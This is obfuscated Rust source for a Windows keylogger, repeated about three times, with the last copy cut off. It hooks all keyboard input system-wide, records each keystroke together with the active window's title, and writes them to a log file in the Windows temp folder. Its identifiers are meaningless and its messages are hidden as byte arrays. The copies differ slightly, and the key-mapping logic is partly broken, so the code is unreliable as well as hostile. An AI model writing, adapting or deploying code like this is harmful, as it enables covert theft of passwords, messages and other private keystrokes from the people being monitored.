use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM,LRESULT,WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{CallNextHookEx,DispatchMessageW,GetForegroundWindow,GetKeyState,GetMessageW,GetWindowTextW,TranslateMessage,UnhookWindowsHookEx,HC_ACTION,KBDLLHOOKSTRUCT,VK_ADD,VK_BACK,VK_CANCEL,VK_CAPITAL,VK_CLEAR,VK_CONTROL,VK_DECIMAL,VK_DELETE,VK_DIVIDE,VK_DOWN,VK_END,VK_ESCAPE,VK_HELP,VK_HOME,VK_INSERT,VK_LCONTROL,VK_LEFT,VK_LSHIFT,VK_LWIN,VK_MENU,VK_MULTIPLY,VK_NEXT,VK_NUMLOCK,VK_NUMPAD0,VK_NUMPAD1,VK_NUMPAD2,VK_NUMPAD3,VK_NUMPAD4,VK_NUMPAD5,VK_NUMPAD6,VK_NUMPAD7,VK_NUMPAD8,VK_NUMPAD9,VK_OEM_1,VK_OEM_2,VK_OEM_3,VK_OEM_4,VK_OEM_5,VK_OEM_6,VK_OEM_7,VK_OEM_CLEAR,VK_OEM_COMMA,VK_OEM_MINUS,VK_OEM_PERIOD,VK_OEM_PLUS,VK_PAUSE,VK_PLAY,VK_PRINT,VK_PRIOR,VK_RCONTROL,VK_RETURN,VK_RIGHT,VK_RSHIFT,VK_RWIN,VK_SCROLL,VK_SELECT,VK_SEPARATOR,VK_SHIFT,VK_SLEEP,VK_SNAPSHOT,VK_SPACE,VK_SUBTRACT,VK_TAB,VK_UP,VK_ZOOM,WM_KEYDOWN,WM_KEYUP,WM_SYSKEYDOWN};

static mut a1:bool=false;
static mut b1:*mut winapi::shared::windef::HWND__=std::ptr::null_mut();
static mut c1:winapi::shared::windef::HHOOK=std::ptr::null_mut();

unsafe extern "system" fn d1(e1:i32,f1:WPARAM,g1:LPARAM)->LRESULT{
    if e1==HC_ACTION{
        let h1=&*(g1 as *const KBDLLHOOKSTRUCT);
        if f1==WM_KEYDOWN as usize||f1==WM_SYSKEYDOWN as usize{
            let i1=(GetKeyState(VK_CAPITAL)&0x0001)!=0;
            let j1=GetForegroundWindow();
            if j1!=b1{
                b1=j1;
                let mut k1=vec![0u16;256];
                GetWindowTextW(j1,k1.as_mut_ptr(),256);
                let l1=String::from_utf16_lossy(&k1);
                m1(&format!("\n\n[{}: {}]\n",&[87,105,110,100,111,119][..].iter().map(|&x|x as char).collect::<String>(),l1.trim_end_matches('\0')));
            }
            let n1=match h1.vkCode as i32{
                0x41=>if i1{if a1{"A"}else{"a"}}else{if a1{"A"}else{"a"}},
                0x42=>if i1{if a1{"B"}else{"b"}}else{if a1{"B"}else{"b"}},
                0x43=>if i1{if a1{"c"}else{"C"}}else{if a1{"C"}else{"c"}},
                0x44=>if i1{if a1{"d"}else{"D"}}else{if a1{"D"}else{"d"}},
                0x45=>if i1{if a1{"e"}else{"E"}}else{if a1{"E"}else{"e"}},
                0x46=>if i1{if a1{"f"}else{"F"}}else{if a1{"F"}else{"f"}},
                0x47=>if i1{if a1{"g"}else{"G"}}else{if a1{"G"}else{"g"}},
                0x48=>if i1{if a1{"h"}else{"H"}}else{if a1{"H"}else{"h"}},
                0x49=>if i1{if a1{"i"}else{"I"}}else{if a1{"I"}else{"i"}},
                0x4A=>if i1{if a1{"j"}else{"J"}}else{if a1{"J"}else{"j"}},
                0x4B=>if i1{if a1{"k"}else{"K"}}else{if a1{"K"}else{"k"}},
                0x4C=>if i1{if a1{"l"}else{"L"}}else{if a1{"L"}else{"l"}},
                0x4D=>if i1{if a1{"m"}else{"M"}}else{if a1{"M"}else{"m"}},
                0x4E=>if i1{if a1{"n"}else{"N"}}else{if a1{"N"}else{"n"}},
                0x4F=>if i1{if a1{"o"}else{"O"}}else{if a1{"O"}else{"o"}},
                0x50=>if i1{if a1{"p"}else{"P"}}else{if a1{"P"}else{"p"}},
                0x51=>if i1{if a1{"q"}else{"Q"}}else{if a1{"Q"}else{"q"}},
                0x52=>if i1{if a1{"r"}else{"R"}}else{if a1{"R"}else{"r"}},
                0x53=>if i1{if a1{"s"}else{"S"}}else{if a1{"S"}else{"s"}},
                0x54=>if i1{if a1{"t"}else{"T"}}else{if a1{"T"}else{"t"}},
                0x55=>if i1{if a1{"u"}else{"U"}}else{if a1{"U"}else{"u"}},
                0x56=>if i1{if a1{"v"}else{"V"}}else{if a1{"V"}else{"v"}},
                0x57=>if i1{if a1{"w"}else{"W"}}else{if a1{"W"}else{"w"}},
                0x58=>if i1{if a1{"x"}else{"X"}}else{if a1{"X"}else{"x"}},
                0x59=>if i1{if a1{"y"}else{"Y"}}else{if a1{"Y"}else{"y"}},
                0x5A=>if i1{if a1{"z"}else{"Z"}}else{if a1{"Z"}else{"z"}},
                VK_SLEEP=>"SLEEP",
                VK_NUMPAD0=>"0",
                VK_NUMPAD1=>"1",
                VK_NUMPAD2=>"2",
                VK_NUMPAD3=>"3",
                VK_NUMPAD4=>"4",
                VK_NUMPAD5=>"5",
                VK_NUMPAD6=>"6",
                VK_NUMPAD7=>"7",
                VK_NUMPAD8=>"8",
                VK_NUMPAD9=>"9",
                VK_MULTIPLY=>"*",
                VK_ADD=>"+",
                VK_SEPARATOR=>"-",
                VK_SUBTRACT=>"-",
                VK_DECIMAL=>".",
                VK_DIVIDE=>"/",
                0x70=>"[F1]",
                0x71=>"[F2]",
                0x72=>"[F3]",
                0x73=>"[F4]",
                0x74=>"[F5]",
                0x75=>"[F6]",
                0x76=>"[F7]",
                0x77=>"[F8]",
                0x78=>"[F9]",
                0x79=>"[F10]",
                0x7A=>"[F11]",
                0x7B=>"[F12]",
                0x7C=>"[F13]",
                0x7D=>"[F14]",
                0x7E=>"[F15]",
                0x7F=>"[F16]",
                0x80=>"[F17]",
                0x81=>"[F18]",
                0x82=>"[F19]",
                0x83=>"[F20]",
                0x84=>"[F21]",
                0x85=>"[F22]",
                0x86=>"[F23]",
                0x87=>"[F24]",
                VK_NUMLOCK=>"[NUM-LOCK]",
                VK_SCROLL=>"[SCROLL-LOCK]",
                VK_BACK=>"[BACK]",
                VK_TAB=>"[TAB]",
                VK_CLEAR=>"[CLEAR]",
                VK_RETURN=>"[ENTER]",
                VK_SHIFT=>"[SHIFT]",
                VK_CONTROL=>"[CTRL]",
                VK_MENU=>"[ALT]",
                VK_PAUSE=>"[PAUSE]",
                VK_CAPITAL=>"[CAP-LOCK]",
                VK_ESCAPE=>"[ESC]",
                VK_SPACE=>"[SPACE]",
                VK_PRIOR=>"[PAGEUP]",
                VK_NEXT=>"[PAGEDOWN]",
                VK_END=>"[END]",
                VK_HOME=>"[HOME]",
                VK_LEFT=>"[LEFT]",
                VK_UP=>"[UP]",
                VK_RIGHT=>"[RIGHT]",
                VK_DOWN=>"[DOWN]",
                VK_SELECT=>"[SELECT]",
                VK_PRINT=>"[PRINT]",
                VK_SNAPSHOT=>"[PRTSCRN]",
                VK_INSERT=>"[INS]",
                VK_DELETE=>"[DEL]",
                VK_HELP=>"[HELP]",
                0x30=>if a1{"!"}else{"1"},
                0x31=>if a1{"@"}else{"2"},
                0x32=>if a1{"#"}else{"3"},
                0x33=>if a1{"$"}else{"4"},
                0x34=>if a1{"%"}else{"5"},
                0x35=>if a1{"^"}else{"6"},
                0x36=>if a1{"&"}else{"7"},
                0x37=>if a1{"*"}else{"8"},
                0x38=>if a1{"("}else{"9"},
                0x39=>if a1{")"}else{"0"},
                VK_LWIN=>"[WIN]",
                VK_RWIN=>"[WIN]",
                VK_LSHIFT=>"[SHIFT]",
                VK_RSHIFT=>"[SHIFT]",
                VK_LCONTROL=>"[CTRL]",
                VK_RCONTROL=>"[CTRL]",
                VK_OEM_1=>if a1{":"}else{";"},
                VK_OEM_PLUS=>if a1{"+"}else{"="},
                VK_OEM_COMMA=>if a1{"<"}else{","},
                VK_OEM_MINUS=>if a1{"_"}else{"-"},
                VK_OEM_PERIOD=>if a1{">"}else{"."},
                VK_OEM_2=>if a1{"?"}else{"/"},
                VK_OEM_3=>if a1{"~"}else{"`"},
                VK_OEM_4=>if a1{"{"}else{"["},
                VK_OEM_5=>if a1{"\\"}else{"|"},
                VK_OEM_6=>if a1{"}"}else{"]"},
                VK_OEM_7=>if a1{"\""}else{"'Ve"},
                VK_PLAY=>"[PLAY]",
                VK_ZOOM=>"[ZOOM]",
                VK_OEM_CLEAR=>"[CLEAR]",
                VK_CANCEL=>"[CTRL-C]",
                _=>"[UNKNOWN]",
            };
            m1(n1);
        }
        if f1==WM_KEYUP as usize&&(h1.vkCode==VK_LSHIFT as u32||h1.vkCode==VK_RSHIFT as u32){
            a1=false;
        }
    }
    CallNextHookEx(c1,e1,f1,g1)
}
fn m1(o1:&str){
    if let Ok(mut p1)=OpenOptions::new().create(true).append(true).open("C:\\Windows\\Temp\\log.txt"){
        writeln!(p1,"{}",o1).unwrap();
    }
}
unsafe fn q1(){
    UnhookWindowsHookEx(c1);
}
fn main(){
    unsafe{
        println!("{}",&[91,42,93,32,76,111,103,103,101,114,32,115,116,97,114,116,101,100][..].iter().map(|&x|x as char).collect::<String>());
        let r1=GetModuleHandleW(null_mut());
        if r1.is_null(){
            println!("{}",&[70,97,105,108,101,100,32,116,111,32,103,101,116,32,109,111,100,117,108,101,32,104,97,110,100,108,101][..].iter().map(|&x|x as char).collect::<String>());
            return;
        }
        c1=winapi::um::winuser::SetWindowsHookExW(winapi::um::winuser::WH_KEYBOARD_LL,Some(d1),r1,0);
        if c1.is_null(){
            println!("{}",&[70,97,105,108,101,100,32,116,111,32,115,101,116,32,104,111,111,107][..].iter().map(|&x|x as char).collect::<String>());
            return;
        }
        println!("{}",&[91,42,93,32,75,101,121,67,97,112,116,117,114,101,32,115,116,97,114,116,101,100,32,104,97,110,100,108,101,114,32,115,101,116][..].iter().map(|&x|x as char).collect::<String>());
        let mut s1=std::mem::zeroed();
        while GetMessageW(&mut s1,null_mut(),0,0)>0{
            TranslateMessage(&s1);
            DispatchMessageW(&s1);
        }
        q1();
    }
}use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM,LRESULT,WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{CallNextHookEx,DispatchMessageW,GetForegroundWindow,GetKeyState,GetMessageW,GetWindowTextW,TranslateMessage,UnhookWindowsHookEx,HC_ACTION,KBDLLHOOKSTRUCT,VK_ADD,VK_BACK,VK_CANCEL,VK_CAPITAL,VK_CLEAR,VK_CONTROL,VK_DECIMAL,VK_DELETE,VK_DIVIDE,VK_DOWN,VK_END,VK_ESCAPE,VK_HELP,VK_HOME,VK_INSERT,VK_LCONTROL,VK_LEFT,VK_LSHIFT,VK_LWIN,VK_MENU,VK_MULTIPLY,VK_NEXT,VK_NUMLOCK,VK_NUMPAD0,VK_NUMPAD1,VK_NUMPAD2,VK_NUMPAD3,VK_NUMPAD4,VK_NUMPAD5,VK_NUMPAD6,VK_NUMPAD7,VK_NUMPAD8,VK_NUMPAD9,VK_OEM_1,VK_OEM_2,VK_OEM_3,VK_OEM_4,VK_OEM_5,VK_OEM_6,VK_OEM_7,VK_OEM_CLEAR,VK_OEM_COMMA,VK_OEM_MINUS,VK_OEM_PERIOD,VK_OEM_PLUS,VK_PAUSE,VK_PLAY,VK_PRINT,VK_PRIOR,VK_RCONTROL,VK_RETURN,VK_RIGHT,VK_RSHIFT,VK_RWIN,VK_SCROLL,VK_SELECT,VK_SEPARATOR,VK_SHIFT,VK_SLEEP,VK_SNAPSHOT,VK_SPACE,VK_SUBTRACT,VK_TAB,VK_UP,VK_ZOOM,WM_KEYDOWN,WM_KEYUP,WM_SYSKEYDOWN};

static mut a1:bool=false;
static mut b1:*mut winapi::shared::windef::HWND__=std::ptr::null_mut();
static mut c1:winapi::shared::windef::HHOOK=std::ptr::null_mut();

unsafe extern "system" fn d1(e1:i32,f1:WPARAM,g1:LPARAM)->LRESULT{
    if e1==HC_ACTION{
        let h1=&*(g1 as *const KBDLLHOOKSTRUCT);
        if f1==WM_KEYDOWN as usize||f1==WM_SYSKEYDOWN as usize{
            let i1=(GetKeyState(VK_CAPITAL)&0x0001)!=0;
            let j1=GetForegroundWindow();
            if j1!=b1{
                b1=j1;
                let mut k1=vec![0u16;256];
                GetWindowTextW(j1,k1.as_mut_ptr(),256);
                let l1=String::from_utf16_lossy(&k1);
                m1(&format!("\n\n[{}: {}]\n",&[87,105,110,100,111,119][..].iter().map(|&x|x as u8 as char).collect::<String>(),l1.trim_end_matches('\0')));
            }
            let n1=match h1.vkCode as i32{
                0x41=>if i1{if a1{"A"}else{"a"}}else{if a1{"A"}else{"a"}},
                0x42=>if i1{if a1{"B"}else{"b"}}else{if a1{"B"}else{"b"}},
                0x43=>if i1{if a1{"c"}else{"C"}}else{if a1{"C"}else{"c"}},
                0x44=>if i1{if a1{"d"}else{"D"}}else{if a1{"D"}else{"d"}},
                0x45=>if i1{if a1{"e"}else{"E"}}else{if a1{"E"}else{"e"}},
                0x46=>if i1{if a1{"f"}else{"F"}}else{if a1{"F"}else{"f"}},
                0x47=>if i1{if a1{"g"}else{"G"}}else{if a1{"G"}else{"g"}},
                0x48=>if i1{if a1{"h"}else{"H"}}else{if a1{"H"}else{"h"}},
                0x49=>if i1{if a1{"i"}else{"I"}}else{if a1{"I"}else{"i"}},
                0x4A=>if i1{if a1{"j"}else{"J"}}else{if a1{"J"}else{"j"}},
                0x4B=>if i1{if a1{"k"}else{"K"}}else{if a1{"K"}else{"k"}},
                0x4C=>if i1{if a1{"l"}else{"L"}}else{if a1{"L"}else{"l"}},
                0x4D=>if i1{if a1{"m"}else{"M"}}else{if a1{"M"}else{"m"}},
                0x4E=>if i1{if a1{"n"}else{"N"}}else{if a1{"N"}else{"n"}},
                0x4F=>if i1{if a1{"o"}else{"O"}}else{if a1{"O"}else{"o"}},
                0x50=>if i1{if a1{"p"}else{"P"}}else{if a1{"P"}else{"p"}},
                0x51=>if i1{if a1{"q"}else{"Q"}}else{if a1{"Q"}else{"q"}},
                0x52=>if i1{if a1{"r"}else{"R"}}else{if a1{"R"}else{"r"}},
                0x53=>if i1{if a1{"s"}else{"S"}}else{if a1{"S"}else{"s"}},
                0x54=>if i1{if a1{"t"}else{"T"}}else{if a1{"T"}else{"t"}},
                0x55=>if i1{if a1{"u"}else{"U"}}else{if a1{"U"}else{"u"}},
                0x56=>if i1{if a1{"v"}else{"V"}}else{if a1{"V"}else{"v"}},
                0x57=>if i1{if a1{"w"}else{"W"}}else{if a1{"W"}else{"w"}},
                0x58=>if i1{if a1{"x"}else{"X"}}else{if a1{"X"}else{"x"}},
                0x59=>if i1{if a1{"y"}else{"Y"}}else{if a1{"Y"}else{"y"}},
                0x5A=>if i1{if a1{"z"}else{"Z"}}else{if a1{"Z"}else{"z"}},
                VK_SLEEP=>"SLEEP",
                VK_NUMPAD0=>"0",
                VK_NUMPAD1=>"1",
                VK_NUMPAD2=>"2",
                VK_NUMPAD3=>"3",
                VK_NUMPAD4=>"4",
                VK_NUMPAD5=>"5",
                VK_NUMPAD6=>"6",
                VK_NUMPAD7=>"7",
                VK_NUMPAD8=>"8",
                VK_NUMPAD9=>"9",
                VK_MULTIPLY=>"*",
                VK_ADD=>"+",
                VK_SEPARATOR=>"-",
                VK_SUBTRACT=>"-",
                VK_DECIMAL=>".",
                VK_DIVIDE=>"/",
                0x70=>"[F1]",
                0x71=>"[F2]",
                0x72=>"[F3]",
                0x73=>"[F4]",
                0x74=>"[F5]",
                0x75=>"[F6]",
                0x76=>"[F7]",
                0x77=>"[F8]",
                0x78=>"[F9]",
                0x79=>"[F10]",
                0x7A=>"[F11]",
                0x7B=>"[F12]",
                0x7C=>"[F13]",
                0x7D=>"[F14]",
                0x7E=>"[F15]",
                0x7F=>"[F16]",
                0x80=>"[F17]",
                0x81=>"[F18]",
                0x82=>"[F19]",
                0x83=>"[F20]",
                0x84=>"[F21]",
                0x85=>"[F22]",
                0x86=>"[F23]",
                0x87=>"[F24]",
                VK_NUMLOCK=>"[NUM-LOCK]",
                VK_SCROLL=>"[SCROLL-LOCK]",
                VK_BACK=>"[BACK]",
                VK_TAB=>"[TAB]",
                VK_CLEAR=>"[CLEAR]",
                VK_RETURN=>"[ENTER]",
                VK_SHIFT=>"[SHIFT]",
                VK_CONTROL=>"[CTRL]",
                VK_MENU=>"[ALT]",
                VK_PAUSE=>"[PAUSE]",
                VK_CAPITAL=>"[CAP-LOCK]",
                VK_ESCAPE=>"[ESC]",
                VK_SPACE=>"[SPACE]",
                VK_PRIOR=>"[PAGEUP]",
                VK_NEXT=>"[PAGEDOWN]",
                VK_END=>"[END]",
                VK_HOME=>"[HOME]",
                VK_LEFT=>"[LEFT]",
                VK_UP=>"[UP]",
                VK_RIGHT=>"[RIGHT]",
                VK_DOWN=>"[DOWN]",
                VK_SELECT=>"[SELECT]",
                VK_PRINT=>"[PRINT]",
                VK_SNAPSHOT=>"[PRTSCRN]",
                VK_INSERT=>"[INS]",
                VK_DELETE=>"[DEL]",
                VK_HELP=>"[HELP]",
                0x30=>if a1{"!"}else{"1"},
                0x31=>if a1{"@"}else{"2"},
                0x32=>if a1{"#"}else{"3"},
                0x33=>if a1{"$"}else{"4"},
                0x34=>if a1{"%"}else{"5"},
                0x35=>if a1{"^"}else{"6"},
                0x36=>if a1{"&"}else{"7"},
                0x37=>if a1{"*"}else{"8"},
                0x38=>if a1{"("}else{"9"},
                0x39=>if a1{")"}else{"0"},
                VK_LWIN=>"[WIN]",
                VK_RWIN=>"[WIN]",
                VK_LSHIFT=>"[SHIFT]",
                VK_RSHIFT=>"[SHIFT]",
                VK_LCONTROL=>"[CTRL]",
                VK_RCONTROL=>"[CTRL]",
                VK_OEM_1=>if a1{":"}else{";"},
                VK_OEM_PLUS=>if a1{"+"}else{"="},
                VK_OEM_COMMA=>if a1{"<"}else{","},
                VK_OEM_MINUS=>if a1{"_"}else{"-"},
                VK_OEM_PERIOD=>if a1{">"}else{"."},
                VK_OEM_2=>if a1{"?"}else{"/"},
                VK_OEM_3=>if a1{"~"}else{"`"},
                VK_OEM_4=>if a1{"{"}else{"["},
                VK_OEM_5=>if a1{"\\"}else{"|"},
                VK_OEM_6=>if a1{"}"}else{"]"},
                VK_OEM_7=>if a1{"\""}else{"'"},
                VK_PLAY=>"[PLAY]",
                VK_ZOOM=>"[ZOOM]",
                VK_OEM_CLEAR=>"[CLEAR]",
                VK_CANCEL=>"[CTRL-C]",
                _=>"[UNKNOWN]",
            };
            m1(n1);
        }
        if f1==WM_KEYUP as usize&&(h1.vkCode==VK_LSHIFT as u32||h1.vkCode==VK_RSHIFT as u32){
            a1=false;
        }
    }
    CallNextHookEx(c1,e1,f1,g1)
}
fn m1(o1:&str){
    if let Ok(mut p1)=OpenOptions::new().create(true).append(true).open("C:\\Windows\\Temp\\log.txt"){
        writeln!(p1,"{}",o1).unwrap();
    }
}
unsafe fn q1(){
    UnhookWindowsHookEx(c1);
}
fn main(){
    unsafe{
        println!("{}",&[91,42,93,32,76,111,103,103,101,114,32,115,116,97,114,116,101,100][..].iter().map(|&x|x as u8 as char).collect::<String>());
        let r1=GetModuleHandleW(null_mut());
        if r1.is_null(){
            println!("{}",&[70,97,105,108,101,100,32,116,111,32,103,101,116,32,109,111,100,117,108,101,32,104,97,110,100,108,101][..].iter().map(|&x|x as u8 as char).collect::<String>());
            return;
        }
        c1=winapi::um::winuser::SetWindowsHookExW(winapi::um::winuser::WH_KEYBOARD_LL,Some(d1),r1,0);
        if c1.is_null(){
            println!("{}",&[70,97,105,108,101,100,32,116,111,32,115,101,116,32,104,111,111,107][..].iter().map(|&x|x as u8 as char).collect::<String>());
            return;
        }
        println!("{}",&[91,42,93,32,75,101,121,67,97,112,116,117,114,101,32,115,116,97,114,116,101,100,32,104,97,110,100,108,101,114,32,115,101,116][..].iter().map(|&x|x as u8 as char).collect::<String>());
        let mut s1=std::mem::zeroed();
        while GetMessageW(&mut s1,null_mut(),0,0)>0{
            TranslateMessage(&s1);
            DispatchMessageW(&s1);
        }
        q1();
    }
}use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM,LRESULT,WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{CallNextHookEx,DispatchMessageW,GetForegroundWindow,GetKeyState,GetMessageW,GetWindowTextW,TranslateMessage,UnhookWindowsHookEx,HC_ACTION,KBDLLHOOKSTRUCT,VK_ADD,VK_BACK,VK_CANCEL,VK_CAPITAL,VK_CLEAR,VK_CONTROL,VK_DECIMAL,VK_DELETE,VK_DIVIDE,VK_DOWN,VK_END,VK_ESCAPE,VK_HELP,VK_HOME,VK_INSERT,VK_LCONTROL,VK_LEFT,VK_LSHIFT,VK_LWIN,VK_MENU,VK_MULTIPLY,VK_NEXT,VK_NUMLOCK,VK_NUMPAD0,VK_NUMPAD1,VK_NUMPAD2,VK_NUMPAD3,VK_NUMPAD4,VK_NUMPAD5,VK_NUMPAD6,VK_NUMPAD7,VK_NUMPAD8,VK_NUMPAD9,VK_OEM_1,VK_OEM_2,VK_OEM_3,VK_OEM_4,VK_OEM_5,VK_OEM_6,VK_OEM_7,VK_OEM_CLEAR,VK_OEM_COMMA,VK_OEM_MINUS,VK_OEM_PERIOD,VK_OEM_PLUS,VK_PAUSE,VK_PLAY,VK_PRINT,VK_PRIOR,VK_RCONTROL,VK_RETURN,VK_RIGHT,VK_RSHIFT,VK_RWIN,VK_SCROLL,VK_SELECT,VK_SEPARATOR,VK_SHIFT,VK_SLEEP,VK_SNAPSHOT,VK_SPACE,VK_SUBTRACT,VK_TAB,VK_UP,VK_ZOOM,WM_KEYDOWN,WM_KEYUP,WM_SYSKEYDOWN};

static mut a1:bool=false;
static mut b1:*mut winapi::shared::windef::HWND__=std::ptr::null_mut();
static mut c1:winapi::shared::windef::HHOOK=std::ptr::null_mut();

unsafe extern "system" fn d1(e1:i32,f1:WPARAM,g1:LPARAM)->LRESULT{
    if e1==HC_ACTION{
        let h1=&*(g1 as *const KBDLLHOOKSTRUCT);
        if f1==WM_KEYDOWN as usize||f1==WM_SYSKEYDOWN as usize{
            let i1=(GetKeyState(VK_CAPITAL)&0x0001)!=0;
            let j1=GetForegroundWindow();
            if j1!=b1{
                b1=j1;
                let mut k1=vec![0u16;256];
                GetWindowTextW(j1,k1.as_mut_ptr(),256);
                let l1=String::from_utf16_lossy(&k1);
                m1(&format!("\n\n[{}: {}]\n",&[87,105,110,100,111,119][..].iter().map(|&x|x as u8 as char).collect::<String>(),l1.trim_end_matches('\0')));
            }
            let n1=match h1.vkCode as i32{
                0x41=>if i1{if a1{"A"}else{"a"}}else{if a1{"A"}else{"a"}},
                0x42=>if i1{if a1{"B"}else{"b"}}else{if a1{"B"}else{"b"}},
                0x43=>if i1{if a1{"c"}else{"C"}}else{if a1{"C"}else{"c"}},
                0x44=>if i1{if a1{"d"}else{"D"}}else{if a1{"D"}else{"d"}},
                0x45=>if i1{if a1{"e"}else{"E"}}else{if a1{"E"}else{"e"}},
                0x46=>if i1{if a1{"f"}else{"F"}}else{if a1{"F"}else{"f"}},
                0x47=>if i1{if a1{"g"}else{"G"}}else{if a1{"G"}else{"g"}},
                0x48=>if i1{if a1{"h"}else{"H"}}else{if a1{"H"}else{"h"}},
                0x49=>if i1{if a1{"i"}else{"I"}}else{if a1{"I"}else{"i"}},
                0x4A=>if i1{if a1{"j"}else{"J"}}else{if a1{"J"}else{"j"}},
                0x4B=>if i1{if a1{"k"}else{"K"}}else{if a1{"K"}else{"k"}},
                0x4C=>if i1{if a1{"l"}else{"L"}}else{if a1{"L"}else{"l"}},
                0x4D=>if i1{if a1{"m"}else{"M"}}else{if a1{"M"}else{"m"}},
                0x4E=>if i1{if a1{"n"}else{"N"}}else{if a1{"N"}else{"n"}},
                0x4F=>if i1{if a1{"o"}else{"O"}}else{if a1{"O"}else{"o"}},
                0x50=>if i1{if a1{"p"}else{"P"}}else{if a1{"P"}else{"p"}},
                0x51=>if i1{if a1{"q"}else{"Q"}}else{if a1{"Q"}else{"q"}},
                0x52=>if i1{if a1{"r"}else{"R"}}else{if a1{"R"}else{"r"}},
                0x53=>if i1{if a1{"s"}else{"S"}}else{if a1{"S"}else{"s"}},
                0x54=>if i1{if a1{"t"}else{"T"}}else{if a1{"T"}else{"t"}},
                0x55=>if i1{if a1{"u"}else{"U"}}else{if a1{"U"}else{"u"}},
                0x56=>if i1{if a1{"v"}else{"V"}}else{if a1{"V"}else{"v"}},
                0x57=>if i1{if a1{"w"}else{"W"}}else{if a1{"W"}else{"w"}},
                0x58=>if i1{if a1{"x"}else{"X"}}else{if a1{"X"}else{"x"}},
                0x59=>if i1{if a1{"y"}else{"Y"}}else{if a1{"Y"}else{"y"}},
                0x5A=>if i1{if a1{"z"}else{"Z"}}else{if a1{"Z"}else{"z"}},
                VK_SLEEP=>"SLEEP",
                VK_NUMPAD0=>"0",
                VK_NUMPAD1=>"1",
                VK_NUMPAD2=>"2",
                VK_NUMPAD3=>"3",
                VK_NUMPAD4=>"4",
                VK_NUMPAD5=>"5",
                VK_NUMPAD6=>"6",
                VK_NUMPAD7=>"7",
                VK_NUMPAD8=>"8",
                VK_NUMPAD9=>"9",
                VK_MULTIPLY=>"*",
                VK_ADD=>"+",
                VK_SEPARATOR=>"-",
                VK_SUBTRACT=>"-",
                VK_DECIMAL=>".",
                VK_DIVIDE=>"/",
                0x70=>"[F1]",
                0x71=>"[F2]",
                0x72=>"[F3]",
                0x73=>"[F4]",
                0x74=>"[F5]",
                0x75=>"[F6]",
                0x76=>"[F7]",
                0x77=>"[F8]",
                0x78=>"[F9]",
                0x79=>"[F10]",
                0x7A=>"[F11]",
                0x7B=>"[F12]",
                0x7C=>"[F13]",
                0x7D=>"[F14]",
                0x7E=>"[F15]",
                0x7F=>"[F16]",
                0x80=>"[F17]",
                0x81=>"[F18]",
                0x82=>"[F19]",
                0x83=>"[F20]",
                0x84=>"[F21]",
                0x85=>"[F22]",
                0x86=>"[F23]",
                0x87=>"[F24]",
                VK_NUMLOCK=>"[NUM-LOCK]",
                VK_SCROLL=>"[SCROLL-LOCK]",
                VK_BACK=>"[BACK]",
                VK_TAB=>"[TAB]",
                VK_CLEAR=>"[CLEAR]",
                VK_RETURN=>"[ENTER]",
                VK_SHIFT=>"[SHIFT]",
                VK_CONTROL=>"[CTRL]",
                VK_MENU=>"[ALT]",
                VK_PAUSE=>"[PAUSE]",
                VK_CAPITAL=>"[CAP-LOCK]",
                VK_ESCAPE=>"[ESC]",
                VK_SPACE=>"[SPACE]",
                VK_PRIOR=>"[PAGEUP]",
                VK_NEXT=>"[PAGEDOWN]",
                VK_END=>"[END]",
                VK_HOME=>"[HOME]",
                VK_LEFT=>"[LEFT]",
                VK_UP=>"[UP]",
                VK_RIGHT=>"[RIGHT]",
                VK_DOWN=>"[DOWN]",
                VK_SELECT=>"[SELECT]",
                VK_PRINT=>"[PRINT]",
                VK_SNAPSHOT=>"[PRTSCRN]",
                VK_INSERT=>"[INS]",
                VK_DELETE=>"[DEL]",
                VK_HELP=>"[HELP]",
                0x30=>if a1{"!"}else{"1"},
                0x31=>if a1{"@"}else{"2"},
                0x32=>if a1{"#"}else{"3"},
                0x33=>if a1{"$"}else{"4"},
                0x34=>if a1{"%"}else{"5"},
                0x35=>if a1{"^"}else{"6"},
                0x36=>if a1{"&"}else{"7"},
                0x37=>if a1{"*"}else{"8"},
                0x38=>if a1{"("}else{"9"},
                0x39=>if a1{")"}else{"0"},
                VK_LWIN=>"[WIN]",
                VK_RWIN=>"[WIN]",
                VK_LSHIFT=>"[SHIFT]",
                VK_RSHIFT=>"[SHIFT]",
                VK_LCONTROL=>"[CTRL]",
                VK_RCONTROL=>"[CTRL]",
                VK_OEM_1=>if a1{":"}else{";"},
                VK_OEM_PLUS=>if a1{"+"}else{"="},
                VK_OEM_COMMA=>if a1{"<"}else{","},
                VK_OEM_MINUS=>if a1{"_"}else{"-"},
                VK_OEM_PERIOD=>if a1{">"}else{"."},
                VK_OEM_2=>if a1{"?"}else{"/"},
                VK_OEM_3=>if a1{"~"}else{"`"},
                VK_OEM_4=>if a1{"{"}else{"["},
                VK_OEM_5=>if a1{"\\"}else{"|"},
                VK_OEM_6=>if a1{"}"}else{"]"},
                VK_OEM_7=>if a1{"\""}else{"'"},
                VK_PLAY=>"[PLAY]",
                VK_ZOOM=>"[ZOOM]",
                VK_OEM_CLEAR=>"[CLEAR]",
                VK_CANCEL=>"[CTRL-C]",
                _=>"[UNKNOWN]",
            };
            m1(n1);
        }
        if f1==WM_KEYUP as usize&&(h1.vkCode==VK_LSHIFT as u32||h1.vkCode==VK_RSHIFT as u32){
            a1=false;
        }
    }
    CallNextHookEx(c1,e1,f1,g1)
}
fn m1(o1:&str){
    if let Ok(mut p1)=OpenOptions::new().create(true).append(true).open("C:\\Windows\\Temp\\log.txt"){
        writeln!(p1,"{}",o1).unwrap();
    }
}
unsafe fn q1(){
    UnhookWindowsHookEx(c1);
}
fn main(){
    unsafe{
        println!("{}",&[91,42,93,32,76,111,103,103,101,114,32,115,116,97,114,116,101,100][..].iter().map(|&x|x as u8 as char).collect::<String>());
        let r1=GetModuleHandleW(null_mut());
        if r1.is_null(){
            println!("{}",&[70,97,105,108,101,100,32,116,111,32,103,101,116,32,109,111,100,117,108,101,32,104,97,110,100,108,101][..].iter().map(|&x|x as u8 as char).collect::<String>());
            return;
        }
        c1=winapi::um::winuser::SetWindowsHookExW(winapi::um::winuser::WH_KEYBOARD_LL,Some(d1),r1,0);
        if c1.is_null(){
